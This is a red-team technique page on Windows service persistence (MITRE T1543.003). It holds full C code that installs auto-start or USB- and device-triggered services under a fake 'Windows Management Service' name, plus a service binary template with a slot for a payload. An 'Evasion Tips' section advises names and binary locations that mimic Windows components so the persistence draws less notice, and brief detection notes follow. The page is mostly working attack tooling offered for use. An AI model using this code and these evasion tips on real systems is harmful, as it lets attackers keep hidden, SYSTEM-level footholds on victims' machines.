# Windows Service Persistence

## Overview

Create a Windows service that runs automatically at boot or when triggered by a device event. Services run as SYSTEM (or a specified account) and survive reboots without user interaction.

- **MITRE ATT&CK**: T1543.003
- **Privilege**: Administrator (SC_MANAGER_CREATE_SERVICE required)
- **Trigger**: System boot (auto-start), delayed boot, or device arrival event
- **Payload requirement**: The binary must implement the Windows Service API (`ServiceMain` + `SetServiceStatus`)

## Start Types

| Type | Constant | Behavior |
|------|----------|---------|
| Auto-start | `SERVICE_AUTO_START` | Starts at boot |
| Auto-start (delayed) | `SERVICE_AUTO_START` + `DelayedAutoStart` | Starts after system is fully booted |
| Demand/trigger | `SERVICE_DEMAND_START` | Starts only when trigger fires (device arrival) |

## Device Trigger Types

Supported device triggers for demand-start services:

| CLI Name | Device Interface | Description |
|----------|-----------------|-------------|
| `usb` | GUID_DEVINTERFACE_VOLUME + DISK + USB_HUB | USB storage/disk/hub |
| `printer` | GUID_DEVINTERFACE_USBPRINT | USB printer |
| `bluetooth` | GUID_BTHPORT_DEVICE_INTERFACE | Bluetooth adapter |
| `camera` | KSCATEGORY_VIDEO_CAMERA | Webcam/camera |
| `mouse` | GUID_DEVINTERFACE_MOUSE | Mouse |
| `keyboard` | GUID_DEVINTERFACE_KEYBOARD | Keyboard |
| `audio` | DEVINTERFACE_AUDIO_RENDER + CAPTURE | Audio device |
| `card` | GUID_DEVINTERFACE_SMARTCARD | Smart card |
| `phone` | GUID_DEVINTERFACE_WPD | Phone/MTP device |
| `adapter` | GUID_DEVINTERFACE_NET | Network adapter (USB) |
| `modem` | GUID_DEVINTERFACE_MODEM | Modem |

## Complete C Implementation

```c
#include <windows.h>
#include <strsafe.h>
#include <shlwapi.h>
#include <stdio.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shlwapi.lib")

BOOL CreateAutoStartServiceW(
    IN PCWSTR pszServiceName,       // Internal service name (identifier)
    IN PCWSTR pszBinaryPath,        // Full path to service binary (may include args in quotes)
    IN BOOL   bDelayedStart,        // TRUE = delayed auto-start
    IN BOOL   bDeviceTrigger,       // TRUE = demand start with device trigger
    IN DWORD  dwTriggerType,        // SERVICE_TRIGGER_TYPE_DEVICE_INTERFACE_ARRIVAL
    IN GUID*  pTriggerGuid          // Device interface GUID (if bDeviceTrigger)
) {
    SC_HANDLE hSCManager    = NULL;
    SC_HANDLE hService      = NULL;
    BOOL      bResult       = FALSE;
    DWORD     dwStartType   = bDeviceTrigger ? SERVICE_DEMAND_START : SERVICE_AUTO_START;

    const PCWSTR pszDisplayName = L"Windows Management Service";
    const PCWSTR pszDescription = L"Provides Windows management capabilities.";

    SERVICE_DESCRIPTIONW ServiceDesc        = { (LPWSTR)pszDescription };
    SERVICE_DELAYED_AUTO_START_INFO Delayed = { TRUE };

    if (!(hSCManager = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE))) {
        if (GetLastError() == ERROR_ACCESS_DENIED)
            printf("[!] Access Denied — run as Administrator\n");
        else
            printf("[!] OpenSCManagerW Failed: %lu\n", GetLastError());
        goto _END;
    }

    hService = CreateServiceW(hSCManager, pszServiceName, pszDisplayName,
        SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
        dwStartType, SERVICE_ERROR_NORMAL, pszBinaryPath,
        NULL, NULL, NULL, NULL, NULL);

    if (!hService) {
        if (GetLastError() == ERROR_SERVICE_EXISTS)
            printf("[!] Service \"%ws\" already exists\n", pszServiceName);
        else
            printf("[!] CreateServiceW Failed: %lu\n", GetLastError());
        goto _END;
    }

    // Set description
    ChangeServiceConfig2W(hService, SERVICE_CONFIG_DESCRIPTION, &ServiceDesc);

    // Set delayed auto-start (only if not device-triggered)
    if (bDelayedStart && !bDeviceTrigger)
        ChangeServiceConfig2W(hService, SERVICE_CONFIG_DELAYED_AUTO_START_INFO, &Delayed);

    // Set device trigger
    if (bDeviceTrigger && pTriggerGuid) {
        SERVICE_TRIGGER Trigger         = { 0 };
        SERVICE_TRIGGER_INFO TriggerInfo= { 0 };

        Trigger.dwTriggerType   = SERVICE_TRIGGER_TYPE_DEVICE_INTERFACE_ARRIVAL;
        Trigger.dwAction        = SERVICE_TRIGGER_ACTION_SERVICE_START;
        Trigger.pTriggerSubtype = pTriggerGuid;
        Trigger.cDataItems      = 0;
        Trigger.pDataItems      = NULL;

        TriggerInfo.cTriggers = 1;
        TriggerInfo.pTriggers = &Trigger;

        if (!ChangeServiceConfig2W(hService, SERVICE_CONFIG_TRIGGER_INFO, &TriggerInfo))
            printf("[!] Failed to set device trigger: %lu\n", GetLastError());
    }

    wprintf(L"[+] Service \"%s\" created\n", pszServiceName);
    wprintf(L"[i] Binary: %s\n", pszBinaryPath);
    wprintf(L"[i] Start: %s\n", bDeviceTrigger ? L"Device Trigger" :
        (bDelayedStart ? L"Auto (Delayed)" : L"Auto"));

    bResult = TRUE;

_END:
    if (hService)  CloseServiceHandle(hService);
    if (hSCManager) CloseServiceHandle(hSCManager);
    return bResult;
}

// Simplified auto-start example:
// CreateAutoStartServiceW(L"WinMgmtSvc", L"\"C:\\Windows\\Tasks\\svc.exe\"", FALSE, FALSE, 0, NULL);

// USB-triggered example (GUID_DEVINTERFACE_VOLUME):
// GUID usbGuid = { 0x53F5630D, 0xB6BF, 0x11D0, { 0x94, 0xF2, 0x00, 0xA0, 0xC9, 0x1E, 0xFB, 0x8B } };
// CreateAutoStartServiceW(L"UsbHandlerSvc", L"C:\\agent.exe", FALSE, TRUE, SERVICE_TRIGGER_TYPE_DEVICE_INTERFACE_ARRIVAL, &usbGuid);
```

## Minimal Service Binary Template (C)

Your service binary must implement the Service Control Manager API:

```c
#include <windows.h>

SERVICE_STATUS          g_ServiceStatus     = { 0 };
SERVICE_STATUS_HANDLE   g_StatusHandle      = NULL;

VOID WINAPI ServiceCtrlHandler(DWORD dwControl) {
    switch (dwControl) {
        case SERVICE_CONTROL_STOP:
            g_ServiceStatus.dwCurrentState = SERVICE_STOPPED;
            SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
            break;
    }
}

VOID WINAPI ServiceMain(DWORD dwArgc, LPWSTR* lpszArgv) {
    g_StatusHandle = RegisterServiceCtrlHandlerW(L"MyService", ServiceCtrlHandler);
    g_ServiceStatus.dwServiceType               = SERVICE_WIN32_OWN_PROCESS;
    g_ServiceStatus.dwCurrentState              = SERVICE_RUNNING;
    g_ServiceStatus.dwControlsAccepted          = SERVICE_ACCEPT_STOP;
    SetServiceStatus(g_StatusHandle, &g_ServiceStatus);

    // === Payload goes here ===
    RunPayload();
    // =========================

    g_ServiceStatus.dwCurrentState = SERVICE_STOPPED;
    SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
}

int wmain(void) {
    SERVICE_TABLE_ENTRYW DispatchTable[] = {
        { L"MyService", (LPSERVICE_MAIN_FUNCTIONW)ServiceMain },
        { NULL, NULL }
    };
    StartServiceCtrlDispatcherW(DispatchTable);
    return 0;
}
```

## Cleanup

```powershell
# Stop and delete service
sc.exe stop "ServiceName"
sc.exe delete "ServiceName"

# PowerShell alternative
Stop-Service -Name "ServiceName" -Force
Remove-Service -Name "ServiceName"
```

## Evasion Tips

- Use service names and display names that blend in: `WinMgmtHelper`, `SecurityHealthAgent`
- Place binary in: `C:\Windows\System32\`, `C:\Program Files\WindowsApps\`
- Delayed auto-start is less suspicious than immediate auto-start
- Device-triggered services (e.g., on USB insertion) only start when needed — lower baseline noise

## Detection Notes

- Sysmon Event ID 12/13: Service registry key creation
- Windows Event Log: System log, Event ID 7045 (new service installed)
- Autoruns detects auto-start services
- sc.exe query / Get-Service lists all services
